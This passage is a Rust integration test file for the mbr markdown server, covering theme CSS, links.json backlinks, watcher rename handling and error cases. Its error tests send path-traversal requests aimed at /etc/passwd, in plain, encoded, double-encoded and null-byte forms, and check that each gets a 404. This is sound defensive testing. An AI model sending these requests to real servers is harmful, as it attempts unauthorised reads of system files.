            let mut config = test_server_config(port, root_dir);
            config.theme = theme;
            let server = mbr::server::Server::init(config).expect("Failed to initialize server");

            server.start().await.expect("test server failed to start");
        });

        tokio::time::sleep(Duration::from_millis(100)).await;

        let client = mbr::http_client(Duration::from_secs(5));

        Self {
            port,
            client,
            _handle: handle,
        }
    }

    fn url(&self, path: &str) -> String {
        format!("http://127.0.0.1:{}{}", self.port, path)
    }

    async fn get(&self, path: &str) -> reqwest::Response {
        self.client
            .get(self.url(path))
            .send()
            .await
            .expect("Request failed")
    }

    #[allow(dead_code)]
    async fn get_text(&self, path: &str) -> String {
        self.get(path)
            .await
            .text()
            .await
            .expect("Failed to get response text")
    }
}

#[tokio::test]
async fn test_pico_css_default_theme() {
    let repo = TestRepo::new();

    let server = TestServerWithTheme::start(&repo, "default").await;
    let response = server.get("/.mbr/pico.min.css").await;

    assert_eq!(response.status(), 200);

    // Default theme should return the classless variant
    let css = response.text().await.unwrap();
    assert!(
        css.contains("Pico CSS") || css.len() > 1000,
        "Should return valid Pico CSS"
    );
}

#[tokio::test]
async fn test_pico_css_color_theme() {
    let repo = TestRepo::new();

    let server = TestServerWithTheme::start(&repo, "amber").await;
    let response = server.get("/.mbr/pico.min.css").await;

    assert_eq!(response.status(), 200);

    // Color theme should return CSS with different content than default
    let css = response.text().await.unwrap();
    assert!(
        css.len() > 1000,
        "Amber theme should return valid CSS content"
    );
}

#[tokio::test]
async fn test_pico_css_fluid_theme() {
    let repo = TestRepo::new();

    let server = TestServerWithTheme::start(&repo, "fluid").await;
    let response = server.get("/.mbr/pico.min.css").await;

    assert_eq!(response.status(), 200);

    let css = response.text().await.unwrap();
    assert!(css.len() > 1000, "Fluid theme should return valid CSS");
}

#[tokio::test]
async fn test_pico_css_fluid_color_theme() {
    let repo = TestRepo::new();

    let server = TestServerWithTheme::start(&repo, "fluid.jade").await;
    let response = server.get("/.mbr/pico.min.css").await;

    assert_eq!(response.status(), 200);

    let css = response.text().await.unwrap();
    assert!(css.len() > 1000, "Fluid jade theme should return valid CSS");
}

#[tokio::test]
async fn test_pico_css_invalid_theme_returns_404() {
    let repo = TestRepo::new();

    let server = TestServerWithTheme::start(&repo, "invalid-theme-name").await;
    let response = server.get("/.mbr/pico.min.css").await;

    // Invalid theme should return 404
    assert_eq!(
        response.status(),
        404,
        "Invalid theme should return 404 status"
    );
}

#[tokio::test]
async fn test_pico_css_empty_theme_uses_default() {
    let repo = TestRepo::new();

    let server = TestServerWithTheme::start(&repo, "").await;
    let response = server.get("/.mbr/pico.min.css").await;

    assert_eq!(response.status(), 200);

    let css = response.text().await.unwrap();
    assert!(css.len() > 1000, "Empty theme should use default CSS");
}

#[tokio::test]
async fn test_pico_css_has_cache_headers() {
    let repo = TestRepo::new();

    let server = TestServerWithTheme::start(&repo, "default").await;
    let response = server.get("/.mbr/pico.min.css").await;

    assert_eq!(response.status(), 200);

    // Check cache headers
    let etag = response.headers().get("etag");
    assert!(etag.is_some(), "Pico CSS response should have ETag header");

    let cache_control = response.headers().get("cache-control");
    assert!(
        cache_control.is_some(),
        "Pico CSS response should have Cache-Control header"
    );
}

// ============================================================================
// Link Tracking Tests (links.json endpoint)
// ============================================================================

#[tokio::test]
async fn test_links_json_returns_valid_structure() {
    let repo = TestRepo::new();
    repo.create_markdown("page.md", "# Test Page\n\n[Other](other/)");
    repo.create_markdown("other.md", "# Other Page");

    let server = TestServer::start(&repo).await;
    let response = server.get("/page/links.json").await;

    assert_eq!(response.status(), 200);

    let content_type = response.headers().get("content-type").unwrap();
    assert!(
        content_type.to_str().unwrap().contains("application/json"),
        "links.json should return JSON content type"
    );

    let body: serde_json::Value = response.json().await.unwrap();

    // Should have inbound and outbound arrays
    assert!(
        body["inbound"].is_array(),
        "Expected 'inbound' array in links.json"
    );
    assert!(
        body["outbound"].is_array(),
        "Expected 'outbound' array in links.json"
    );
}

#[tokio::test]
async fn test_links_json_contains_outbound_links() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "source.md",
        "# Source\n\n[Link to Target](target/)\n\n[External](https://example.com)",
    );
    repo.create_markdown("target.md", "# Target Page");

    let server = TestServer::start(&repo).await;
    let body: serde_json::Value = server.get("/source/links.json").await.json().await.unwrap();

    let outbound = body["outbound"].as_array().unwrap();

    // Should have at least one internal link
    let has_internal = outbound.iter().any(|l| {
        l["to"].as_str().unwrap().contains("target") && l["internal"].as_bool() == Some(true)
    });
    assert!(
        has_internal,
        "Should have internal link to target: {:?}",
        outbound
    );

    // Should have external link
    let has_external = outbound.iter().any(|l| {
        l["to"].as_str().unwrap().contains("example.com") && l["internal"].as_bool() == Some(false)
    });
    assert!(
        has_external,
        "Should have external link to example.com: {:?}",
        outbound
    );
}

/// The server resolves outbound destinations through the same
/// `link_index::resolve_outbound_links` as the static build, so both publish
/// the same site-absolute targets (the build test holds it to this fixture
/// too). Extension-style links (`editing.md`) used to come out as
/// `/modes/editing.md/`, a URL no page has.
#[tokio::test]
async fn test_links_json_outbound_targets_are_site_absolute() {
    let repo = TestRepo::new();
    let expected = common::create_link_resolution_fixture(&repo);

    let server = TestServer::start(&repo).await;

    for (page, targets) in expected {
        let body: serde_json::Value = server
            .get(&format!("{page}links.json"))
            .await
            .json()
            .await
            .unwrap();
        assert_eq!(
            common::outbound_targets(&body),
            targets,
            "outbound targets of {page}"
        );
    }
}

#[tokio::test]
async fn test_links_json_contains_inbound_links() {
    let repo = TestRepo::new();
    // Create source page that links to target
    repo.create_markdown("source.md", "# Source\n\n[See the Target](target/)");
    // Create target page
    repo.create_markdown("target.md", "# Target Page");

    let server = TestServer::start(&repo).await;

    // First, load the source page to populate the link cache
    let _ = server.get("/source/").await;

    // Now get links for the target page - should show inbound link from source
    let body: serde_json::Value = server.get("/target/links.json").await.json().await.unwrap();

    let inbound = body["inbound"].as_array().unwrap();

    let has_inbound_from_source = inbound
        .iter()
        .any(|l| l["from"].as_str().unwrap().contains("source"));
    assert!(
        has_inbound_from_source,
        "Target should have inbound link from source: {:?}",
        inbound
    );
}

#[tokio::test]
async fn test_links_json_outbound_includes_anchor() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "page.md",
        "# Page\n\n[Section Link](other/#section-heading)",
    );
    repo.create_markdown("other.md", "# Other\n\n## Section Heading");

    let server = TestServer::start(&repo).await;
    let body: serde_json::Value = server.get("/page/links.json").await.json().await.unwrap();

    let outbound = body["outbound"].as_array().unwrap();

    let link_with_anchor = outbound
        .iter()
        .find(|l| l["to"].as_str().unwrap().contains("other"));
    assert!(
        link_with_anchor.is_some(),
        "Should have link to other page: {:?}",
        outbound
    );

    let anchor = link_with_anchor.unwrap()["anchor"].as_str();
    assert!(
        anchor.is_some() && anchor.unwrap().contains("section"),
        "Link should have anchor: {:?}",
        link_with_anchor
    );
}

#[tokio::test]
async fn test_links_json_404_for_nonexistent_page() {
    let repo = TestRepo::new();
    repo.create_markdown("exists.md", "# Exists");

    let server = TestServer::start(&repo).await;
    let response = server.get("/nonexistent/links.json").await;

    assert_eq!(
        response.status(),
        404,
        "links.json for nonexistent page should return 404"
    );
}

#[tokio::test]
async fn test_links_json_empty_for_page_with_no_links() {
    let repo = TestRepo::new();
    repo.create_markdown("isolated.md", "# Isolated Page\n\nNo links here.");

    let server = TestServer::start(&repo).await;
    let body: serde_json::Value = server
        .get("/isolated/links.json")
        .await
        .json()
        .await
        .unwrap();

    let outbound = body["outbound"].as_array().unwrap();
    let inbound = body["inbound"].as_array().unwrap();

    assert!(
        outbound.is_empty(),
        "Isolated page should have no outbound links"
    );
    assert!(
        inbound.is_empty(),
        "Isolated page should have no inbound links"
    );
}

/// Rendering a page refreshes its cached outbound links, including when the
/// edit removed the last link. `LinkCache` has no TTL and nothing else
/// overwrites an entry, so skipping the insert for an empty list left
/// links.json serving the pre-edit links for the life of the process.
#[tokio::test]
async fn test_links_json_reflects_removed_links_after_edit() {
    let repo = TestRepo::new();
    let source = repo.create_markdown("source.md", "# Source\n\n[Link to Target](target/)");
    repo.create_markdown("target.md", "# Target Page");

    let server = TestServer::start(&repo).await;

    let before: serde_json::Value = server.get("/source/links.json").await.json().await.unwrap();
    assert!(
        before["outbound"]
            .as_array()
            .unwrap()
            .iter()
            .any(|l| l["to"].as_str().unwrap().contains("target")),
        "precondition: the link must be cached first: {:?}",
        before["outbound"]
    );

    // Drop the only link, then re-render the page (as a browser reload would).
    std::fs::write(&source, "# Source\n\nThe link is gone.").expect("rewrite source");
    assert_eq!(server.get("/source/").await.status(), 200);

    let after: serde_json::Value = server.get("/source/links.json").await.json().await.unwrap();
    assert!(
        after["outbound"].as_array().unwrap().is_empty(),
        "links.json must not keep serving the removed link: {:?}",
        after["outbound"]
    );
}

/// An externally edited file must eventually be reflected in *other* pages'
/// links.json. The mini-graph BFS fetches links.json for neighbour pages, and
/// neither link cache re-checks mtimes, so a watcher batch that does not drop
/// them serves pre-edit links until the 300 s inbound TTL (never, for the
/// outbound cache, which has no TTL at all).
// Needs events from disk, which only the `watcher` feature produces.
#[cfg(feature = "watcher")]
#[tokio::test]
async fn test_links_json_refreshes_after_watcher_sees_external_edit() {
    let repo = TestRepo::new();
    let source = repo.create_markdown("source.md", "# Source\n\n[See the Target](target/)");
    repo.create_markdown("target.md", "# Target Page");

    let server = TestServer::start(&repo).await;
    // The watcher is initialized on a background thread; an edit that lands
    // before it is listening is simply never seen.
    tokio::time::sleep(Duration::from_millis(750)).await;

    let before: serde_json::Value = server.get("/target/links.json").await.json().await.unwrap();
    assert!(
        before["inbound"]
            .as_array()
            .unwrap()
            .iter()
            .any(|l| l["from"].as_str().unwrap().contains("source")),
        "precondition: the backlink must be cached first: {:?}",
        before["inbound"]
    );

    // Edit outside the server (as an editor or `git pull` would).
    let edited = "# Source\n\nThe link is gone.";
    std::fs::write(&source, edited).expect("rewrite source");

    // Watcher event + 2 s debounce + rescan; poll rather than sleeping blind,
    // re-touching the file so a dropped first event cannot hang the test.
    let deadline = tokio::time::Instant::now() + Duration::from_secs(30);
    loop {
        let body: serde_json::Value = server.get("/target/links.json").await.json().await.unwrap();
        if body["inbound"].as_array().unwrap().is_empty() {
            return;
        }
        assert!(
            tokio::time::Instant::now() < deadline,
            "links.json still served the stale backlink: {:?}",
            body["inbound"]
        );
        tokio::time::sleep(Duration::from_millis(500)).await;
        std::fs::write(&source, edited).expect("re-touch source");
    }
}

/// The `url_path`s of `site.json`'s notes, sorted.
#[cfg(feature = "watcher")]
async fn indexed_urls(server: &TestServer) -> Vec<String> {
    let site: serde_json::Value = server.get("/.mbr/site.json").await.json().await.unwrap();
    sorted_urls(&site["markdown_files"])
}

/// The `url_path`s of `media.json`'s files, sorted.
#[cfg(feature = "watcher")]
async fn media_urls(server: &TestServer) -> Vec<String> {
    let media: serde_json::Value = server.get("/.mbr/media.json").await.json().await.unwrap();
    sorted_urls(&media["other_files"])
}

#[cfg(feature = "watcher")]
fn sorted_urls(files: &serde_json::Value) -> Vec<String> {
    let mut urls: Vec<String> = files
        .as_array()
        .expect("a list of files")
        .iter()
        .map(|file| file["url_path"].as_str().unwrap().to_owned())
        .collect();
    urls.sort();
    urls
}

/// Polls `read` until it returns `expected`. The change task debounces for
/// two seconds, and the disk's own events can be late under load.
#[cfg(feature = "watcher")]
async fn eventually<T, F>(what: &str, expected: T, read: impl Fn() -> F)
where
    T: PartialEq + std::fmt::Debug,
    F: Future<Output = T>,
{
    let deadline = tokio::time::Instant::now() + Duration::from_secs(30);
    loop {
        let seen = read().await;
        if seen == expected {
            return;
        }
        assert!(
            tokio::time::Instant::now() < deadline,
            "{what}: expected {expected:?}, still {seen:?}"
        );
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
}

/// A server on `repo` whose watcher is known to be delivering events: a
/// rename cannot be repeated until it is noticed, as a write can. The probe
/// is a note the index picks up (rewritten until it does), then deleted.
#[cfg(feature = "watcher")]
async fn start_watched(repo: &TestRepo) -> TestServer {
    let server = TestServer::start(repo).await;
    server.wait_for_scan().await;
    let before = indexed_urls(&server).await;
    let probe = repo.path().join("watcher-probe.md");
    let deadline = tokio::time::Instant::now() + Duration::from_secs(30);
    while !indexed_urls(&server)
        .await
        .contains(&"/watcher-probe/".to_owned())
    {
        assert!(
            tokio::time::Instant::now() < deadline,
            "the watcher never reported the probe"
        );
        std::fs::write(&probe, "# Probe").unwrap();
        tokio::time::sleep(Duration::from_millis(500)).await;
    }
    std::fs::remove_file(&probe).unwrap();
    eventually("the probe is gone again", before, || indexed_urls(&server)).await;
    server
}

/// A renamed note used to keep its old entry until mbr restarted: the watcher
/// reports a rename as a modification, and a modified note that could not be
/// read was left alone. Everything derived from the index has to follow.
#[cfg(feature = "watcher")]
#[tokio::test]
async fn test_a_renamed_note_leaves_every_index() {
    let repo = TestRepo::new();
    let old = repo.create_markdown(
        "beta.md",
        "---\ntags: [greek]\n---\n# Beta\n\n[Alpha](/alpha/)\n\n- [ ] a task\n",
    );
    repo.create_markdown("alpha.md", "# Alpha\n");
    let server = start_watched(&repo).await;
    let sources = || async {
        let links: serde_json::Value = server.get("/alpha/links.json").await.json().await.unwrap();
        let mut from: Vec<String> = links["inbound"]
            .as_array()
            .unwrap()
            .iter()
            .map(|link| link["from"].as_str().unwrap().to_owned())
            .collect();
        from.sort();
        from
    };
    let task_pages = || async {
        let response = server.post_json("/.mbr/tasks", "{}").await;
        let tasks: serde_json::Value = response.json().await.unwrap();
        tasks["groups"]
            .as_array()
            .unwrap()
            .iter()
            .flat_map(|group| group["tasks"].as_array().unwrap())
            .map(|task| task["url_path"].as_str().unwrap().to_owned())
            .collect::<Vec<_>>()
    };
    eventually("backlink before", vec!["/beta/".to_owned()], sources).await;
    assert_eq!(task_pages().await, ["/beta/"]);

    std::fs::rename(&old, repo.path().join("beta2.md")).unwrap();

    let expected = ["/alpha/", "/beta2/"].map(str::to_owned).to_vec();
    eventually("site.json", expected, || indexed_urls(&server)).await;
    eventually("backlinks", vec!["/beta2/".to_owned()], sources).await;
    assert_eq!(task_pages().await, ["/beta2/"]);
    let tag_page = server.get_text("/tags/greek/").await;
    assert!(tag_page.contains("beta2/"), "{tag_page}");
    assert!(!tag_page.contains("beta/"), "{tag_page}");
    assert_eq!(server.get("/beta/").await.status(), 404);
}

/// Moving a note out of the repository (the Trash is a move too) reports only
/// the old path.
#[cfg(feature = "watcher")]
#[tokio::test]
async fn test_a_note_moved_out_of_the_repository_leaves_the_index() {
    let elsewhere = TestRepo::new();
    let repo = TestRepo::new();
    let beta = repo.create_markdown("beta.md", "# Beta\n");
    repo.create_markdown("alpha.md", "# Alpha\n");
    let server = start_watched(&repo).await;

    std::fs::rename(&beta, elsewhere.path().join("beta.md")).unwrap();

    let expected = vec!["/alpha/".to_owned()];
    eventually("site.json", expected, || indexed_urls(&server)).await;
}

/// Renaming a folder reports the folder alone, never what is in it. The
/// folder's name being a prefix of another's must not take that one along.
#[cfg(feature = "watcher")]
#[tokio::test]
async fn test_a_renamed_folder_takes_its_notes_and_files_along() {
    let repo = TestRepo::new();
    repo.create_markdown("trip/rome.md", "# Rome\n");
    repo.create_markdown("trip/2024/oslo.md", "# Oslo\n");
    repo.create_markdown("trips/other.md", "# Other\n");
    repo.create_static_file("trip/map.png", b"png");
    let server = start_watched(&repo).await;
    eventually("media before", vec!["/trip/map.png".to_owned()], || {
        media_urls(&server)
    })
    .await;

    std::fs::rename(repo.path().join("trip"), repo.path().join("travel")).unwrap();

    let expected = ["/travel/2024/oslo/", "/travel/rome/", "/trips/other/"];
    eventually("site.json", expected.map(str::to_owned).to_vec(), || {
        indexed_urls(&server)
    })
    .await;
    eventually("media.json", vec!["/travel/map.png".to_owned()], || {
        media_urls(&server)
    })
    .await;
}

/// A folder moved out of the repository takes its notes out of the index, and
/// one moved in brings them.
#[cfg(feature = "watcher")]
#[tokio::test]
async fn test_a_folder_moved_out_and_back_in_leaves_and_joins_the_index() {
    let elsewhere = TestRepo::new();
    let repo = TestRepo::new();
    repo.create_markdown("alpha.md", "# Alpha\n");
    repo.create_markdown("trip/rome.md", "# Rome\n");
    repo.create_markdown("trip/2024/oslo.md", "# Oslo\n");
    let server = start_watched(&repo).await;
    let away = elsewhere.path().join("trip");

    std::fs::rename(repo.path().join("trip"), &away).unwrap();
    let expected = vec!["/alpha/".to_owned()];
    eventually("moved out", expected, || indexed_urls(&server)).await;

    std::fs::rename(&away, repo.path().join("back")).unwrap();
    let expected = ["/alpha/", "/back/2024/oslo/", "/back/rome/"];
    eventually("moved in", expected.map(str::to_owned).to_vec(), || {
        indexed_urls(&server)
    })
    .await;
}

/// A renamed asset: its old entry goes, its new one appears.
#[cfg(feature = "watcher")]
#[tokio::test]
async fn test_a_renamed_asset_moves_in_media_json() {
    let repo = TestRepo::new();
    repo.create_markdown("alpha.md", "# Alpha\n");
    let image = repo.create_static_file("one.png", b"png");
    let server = start_watched(&repo).await;

    std::fs::rename(&image, repo.path().join("two.png")).unwrap();

    eventually("media.json", vec!["/two.png".to_owned()], || {
        media_urls(&server)
    })
    .await;
}

/// On a case-insensitive disk (macOS, Windows) the old spelling still opens
/// the file after the rename, so "is it there?" cannot tell.
#[cfg(feature = "watcher")]
#[tokio::test]
async fn test_a_rename_that_only_changes_case_moves_the_entry() {
    let repo = TestRepo::new();
    let note = repo.create_markdown("readme.md", "# Read me\n");
    repo.create_markdown("docs/guide.md", "# Guide\n");
    let server = start_watched(&repo).await;

    std::fs::rename(&note, repo.path().join("README.md")).unwrap();
    std::fs::rename(repo.path().join("docs"), repo.path().join("Docs")).unwrap();

    let expected = ["/Docs/guide/", "/README/"].map(str::to_owned).to_vec();
    eventually("site.json", expected, || indexed_urls(&server)).await;
}

/// Helper to start a server with link tracking disabled
struct TestServerNoLinkTracking {
    port: u16,
    client: reqwest::Client,
    _handle: tokio::task::JoinHandle<()>,
}

impl TestServerNoLinkTracking {
    async fn start(repo: &TestRepo) -> Self {
        let port = find_available_port();
        let root_dir = repo.path().to_path_buf();

        let handle = tokio::spawn(async move {
            let mut config = test_server_config(port, root_dir);
            config.link_tracking = false; // DISABLED
            let server = mbr::server::Server::init(config).expect("Failed to initialize server");

            server.start().await.expect("test server failed to start");
        });

        tokio::time::sleep(Duration::from_millis(100)).await;

        let client = mbr::http_client(Duration::from_secs(5));

        Self {
            port,
            client,
            _handle: handle,
        }
    }

    fn url(&self, path: &str) -> String {
        format!("http://127.0.0.1:{}{}", self.port, path)
    }

    async fn get(&self, path: &str) -> reqwest::Response {
        self.client
            .get(self.url(path))
            .send()
            .await
            .expect("Request failed")
    }
}

#[tokio::test]
async fn test_links_json_404_when_link_tracking_disabled() {
    let repo = TestRepo::new();
    repo.create_markdown("page.md", "# Page\n\n[Link](other/)");
    repo.create_markdown("other.md", "# Other");

    let server = TestServerNoLinkTracking::start(&repo).await;
    let response = server.get("/page/links.json").await;

    assert_eq!(
        response.status(),
        404,
        "links.json should return 404 when link tracking is disabled"
    );
}

// ============================================================================
// Error Scenario Tests
// ============================================================================

#[tokio::test]
async fn test_path_traversal_returns_404() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello");

    let server = TestServer::start(&repo).await;

    // Basic path traversal attempt
    let response = server.get("/../../etc/passwd").await;
    assert_eq!(
        response.status(),
        404,
        "Path traversal should return 404, not expose system files"
    );
}

#[tokio::test]
async fn test_path_traversal_url_encoded_returns_404() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello");

    let server = TestServer::start(&repo).await;

    // URL-encoded path traversal attempt
    let response = server.get("/%2e%2e%2f%2e%2e%2fetc/passwd").await;
    assert_eq!(
        response.status(),
        404,
        "URL-encoded path traversal should return 404"
    );
}

#[tokio::test]
async fn test_double_encoded_path_traversal_returns_404() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello");

    let server = TestServer::start(&repo).await;

    // Double URL-encoded path traversal
    let response = server
        .get("/%252e%252e%252f%252e%252e%252fetc/passwd")
        .await;
    assert_eq!(
        response.status(),
        404,
        "Double-encoded path traversal should return 404"
    );
}

#[tokio::test]
async fn test_malformed_frontmatter_still_renders() {
    let repo = TestRepo::new();
    // Invalid YAML: unclosed string
    repo.create_markdown(
        "malformed.md",
        "---\ntitle: \"Unclosed string\n---\n\n# Content Still Works",
    );

    let server = TestServer::start(&repo).await;
    let response = server.get("/malformed/").await;

    // Should still render (gracefully handle malformed frontmatter)
    assert_eq!(
        response.status(),
        200,
        "Malformed frontmatter should not prevent page from rendering"
    );
    let html = response.text().await.unwrap();
    assert_html_contains(&html, "Content Still Works");
}

#[tokio::test]
async fn test_invalid_yaml_frontmatter_renders() {
    let repo = TestRepo::new();
    // Invalid YAML: bad indentation
    repo.create_markdown(
        "bad-yaml.md",
        "---\ntitle: Test\n   invalid: indentation\n---\n\n# Works Anyway",
    );

    let server = TestServer::start(&repo).await;
    let response = server.get("/bad-yaml/").await;

    assert_eq!(response.status(), 200);
    let html = response.text().await.unwrap();
    assert_html_contains(&html, "Works Anyway");
}

#[tokio::test]
async fn test_file_with_spaces_in_path() {
    let repo = TestRepo::new();
    repo.create_dir("my folder");
    repo.create_markdown("my folder/my file.md", "# Spaces Work");

    let server = TestServer::start(&repo).await;

    // URL-encoded spaces
    let response = server.get("/my%20folder/my%20file/").await;
    assert_eq!(response.status(), 200);
    let html = response.text().await.unwrap();
    assert_html_contains(&html, "Spaces Work");
}

#[tokio::test]
async fn test_file_with_unicode_in_path() {
    let repo = TestRepo::new();
    repo.create_dir("文档"); // Chinese for "documents"
    repo.create_markdown("文档/测试.md", "# Unicode Works");

    let server = TestServer::start(&repo).await;

    // URL-encoded unicode path
    let encoded_path = "/%E6%96%87%E6%A1%A3/%E6%B5%8B%E8%AF%95/";
    let response = server.get(encoded_path).await;
    assert_eq!(response.status(), 200);
    let html = response.text().await.unwrap();
    assert_html_contains(&html, "Unicode Works");
}

#[tokio::test]
async fn test_nonexistent_path_returns_404() {
    let repo = TestRepo::new();
    repo.create_markdown("exists.md", "# Exists");

    let server = TestServer::start(&repo).await;

    let response = server.get("/does-not-exist/").await;
    assert_eq!(response.status(), 404);
}

#[tokio::test]
async fn test_deep_nonexistent_path_returns_404() {
    let repo = TestRepo::new();
    repo.create_dir("real");
    repo.create_markdown("real/exists.md", "# Exists");

    let server = TestServer::start(&repo).await;

    let response = server.get("/real/fake/deep/path/").await;
    assert_eq!(response.status(), 404);
}

#[tokio::test]
async fn test_null_byte_in_path_returns_404() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello");

    let server = TestServer::start(&repo).await;

    // Null byte in URL
    let response = server.get("/readme%00.md").await;
    assert_eq!(
        response.status(),
        404,
        "Null byte in path should return 404"
    );
}

#[tokio::test]
async fn test_very_long_path_returns_404() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello");

    let server = TestServer::start(&repo).await;

    // Very long path (1000 characters)
    let long_segment = "a".repeat(200);
    let long_path = format!(
        "/{}/{}/{}/{}/{}/",
        long_segment, long_segment, long_segment, long_segment, long_segment
    );
    let response = server.get(&long_path).await;

    // Should return 404 (not crash or hang)
    assert_eq!(response.status(), 404);
}

// Note: Dot file filtering (e.g., .env, .git) is not currently implemented.
// The server serves all static files. This could be a future security enhancement.

#[tokio::test]
async fn test_empty_markdown_file() {
    let repo = TestRepo::new();
    repo.create_markdown("empty.md", "");

    let server = TestServer::start(&repo).await;
    let response = server.get("/empty/").await;

    assert_eq!(response.status(), 200, "Empty markdown should still render");
}

#[tokio::test]
async fn test_markdown_with_only_frontmatter() {
    let repo = TestRepo::new();
    repo.create_markdown("only-frontmatter.md", "---\ntitle: Just Frontmatter\n---\n");

    let server = TestServer::start(&repo).await;
    let response = server.get("/only-frontmatter/").await;

    assert_eq!(
        response.status(),
        200,
        "Markdown with only frontmatter should render"
    );
}

// ============================================================================
// PDF Cover Sidecar Tests (media-metadata feature)
// ============================================================================

/// Test that a pre-generated sidecar file is served instead of dynamically generating.
#[cfg(feature = "media-metadata")]
#[tokio::test]
async fn test_pdf_cover_serves_from_sidecar() {
    let repo = TestRepo::new();

    // Copy a real PDF to the test repo
    let test_pdf_src = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/pdfs/DGA.pdf");
    let pdf_path = repo.path().join("docs/test.pdf");
    std::fs::create_dir_all(repo.path().join("docs")).unwrap();
    std::fs::copy(&test_pdf_src, &pdf_path).unwrap();

    // Create a fake sidecar file (JPEG with magic bytes)
    let sidecar_path = repo.path().join("docs/test.pdf.cover.jpg");
    // Create a minimal valid JPEG (1x1 pixel, red)
    // This is a valid JPEG that decodes to a 1x1 red pixel
    let jpg_data: Vec<u8> = vec![
        0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10, 0x4A, 0x46, // JPEG SOI + APP0
        0x49, 0x46, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, // JFIF header
        0x00, 0x01, 0x00, 0x00, 0xFF, 0xDB, 0x00, 0x43, // DQT marker
        0x00, 0x08, 0x06, 0x06, 0x07, 0x06, 0x05, 0x08, // Quantization table
        0x07, 0x07, 0x07, 0x09, 0x09, 0x08, 0x0A, 0x0C, //
        0x14, 0x0D, 0x0C, 0x0B, 0x0B, 0x0C, 0x19, 0x12, //
        0x13, 0x0F, 0x14, 0x1D, 0x1A, 0x1F, 0x1E, 0x1D, //
        0x1A, 0x1C, 0x1C, 0x20, 0x24, 0x2E, 0x27, 0x20, //
        0x22, 0x2C, 0x23, 0x1C, 0x1C, 0x28, 0x37, 0x29, //
        0x2C, 0x30, 0x31, 0x34, 0x34, 0x34, 0x1F, 0x27, //
        0x39, 0x3D, 0x38, 0x32, 0x3C, 0x2E, 0x33, 0x34, //
        0x32, 0xFF, 0xC0, 0x00, 0x0B, 0x08, 0x00, 0x01, // SOF0 marker (1x1)
        0x00, 0x01, 0x01, 0x01, 0x11, 0x00, 0xFF, 0xC4, // DHT marker
        0x00, 0x1F, 0x00, 0x00, 0x01, 0x05, 0x01, 0x01, // Huffman table
        0x01, 0x01, 0x01, 0x01, 0x00, 0x00, 0x00, 0x00, //
        0x00, 0x00, 0x00, 0x00, 0x01, 0x02, 0x03, 0x04, //
        0x05, 0x06, 0x07, 0x08, 0x09, 0x0A, 0x0B, 0xFF, //
        0xC4, 0x00, 0xB5, 0x10, 0x00, 0x02, 0x01, 0x03, // AC Huffman table
        0x03, 0x02, 0x04, 0x03, 0x05, 0x05, 0x04, 0x04, //
        0x00, 0x00, 0x01, 0x7D, 0x01, 0x02, 0x03, 0x00, //
        0x04, 0x11, 0x05, 0x12, 0x21, 0x31, 0x41, 0x06, //
        0x13, 0x51, 0x61, 0x07, 0x22, 0x71, 0x14, 0x32, //
        0x81, 0x91, 0xA1, 0x08, 0x23, 0x42, 0xB1, 0xC1, //
        0x15, 0x52, 0xD1, 0xF0, 0x24, 0x33, 0x62, 0x72, //
        0x82, 0x09, 0x0A, 0x16, 0x17, 0x18, 0x19, 0x1A, //
        0x25, 0x26, 0x27, 0x28, 0x29, 0x2A, 0x34, 0x35, //
        0x36, 0x37, 0x38, 0x39, 0x3A, 0x43, 0x44, 0x45, //
        0x46, 0x47, 0x48, 0x49, 0x4A, 0x53, 0x54, 0x55, //
        0x56, 0x57, 0x58, 0x59, 0x5A, 0x63, 0x64, 0x65, //
        0x66, 0x67, 0x68, 0x69, 0x6A, 0x73, 0x74, 0x75, //
        0x76, 0x77, 0x78, 0x79, 0x7A, 0x83, 0x84, 0x85, //
        0x86, 0x87, 0x88, 0x89, 0x8A, 0x92, 0x93, 0x94, //
        0x95, 0x96, 0x97, 0x98, 0x99, 0x9A, 0xA2, 0xA3, //
        0xA4, 0xA5, 0xA6, 0xA7, 0xA8, 0xA9, 0xAA, 0xB2, //
        0xB3, 0xB4, 0xB5, 0xB6, 0xB7, 0xB8, 0xB9, 0xBA, //
        0xC2, 0xC3, 0xC4, 0xC5, 0xC6, 0xC7, 0xC8, 0xC9, //
        0xCA, 0xD2, 0xD3, 0xD4, 0xD5, 0xD6, 0xD7, 0xD8, //
        0xD9, 0xDA, 0xE1, 0xE2, 0xE3, 0xE4, 0xE5, 0xE6, //
        0xE7, 0xE8, 0xE9, 0xEA, 0xF1, 0xF2, 0xF3, 0xF4, //
        0xF5, 0xF6, 0xF7, 0xF8, 0xF9, 0xFA, 0xFF, 0xDA, // SOS marker
        0x00, 0x08, 0x01, 0x01, 0x00, 0x00, 0x3F, 0x00, //
        0x7F, 0xFF, 0xD9, // Image data + EOI
    ];
    std::fs::write(&sidecar_path, &jpg_data).unwrap();

    // Wait a bit to ensure mtime difference
    std::thread::sleep(std::time::Duration::from_millis(100));

    // Touch the sidecar to ensure it's newer than the PDF
    let now = std::time::SystemTime::now();
    set_mtime(&sidecar_path, now);

    let server = TestServer::start(&repo).await;
    let response = server.get("/docs/test.pdf.cover.jpg").await;

    assert_eq!(response.status(), 200);
    assert_eq!(
        response.headers().get("content-type").unwrap(),
        "image/jpeg"
    );

    let body = response.bytes().await.unwrap();
    // Should serve our fake sidecar, not the dynamically generated one
    // (our sidecar is tiny, a real generated one would be much larger)
    assert_eq!(
        body.len(),
        jpg_data.len(),
        "Should serve the pre-generated sidecar file"
    );
}

/// Test that a stale sidecar falls back to serving the stale sidecar when regeneration fails.
///
/// This test verifies graceful degradation: when the PDF is newer than the sidecar,
/// we attempt to regenerate, but if that fails (e.g., pdfium not available), we
/// serve the stale sidecar rather than returning an error.
#[cfg(feature = "media-metadata")]
#[tokio::test]
async fn test_pdf_cover_stale_sidecar_serves_gracefully() {
    let repo = TestRepo::new();

    // Copy a real PDF to the test repo
    let test_pdf_src = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/pdfs/DGA.pdf");
    let pdf_path = repo.path().join("docs/test.pdf");
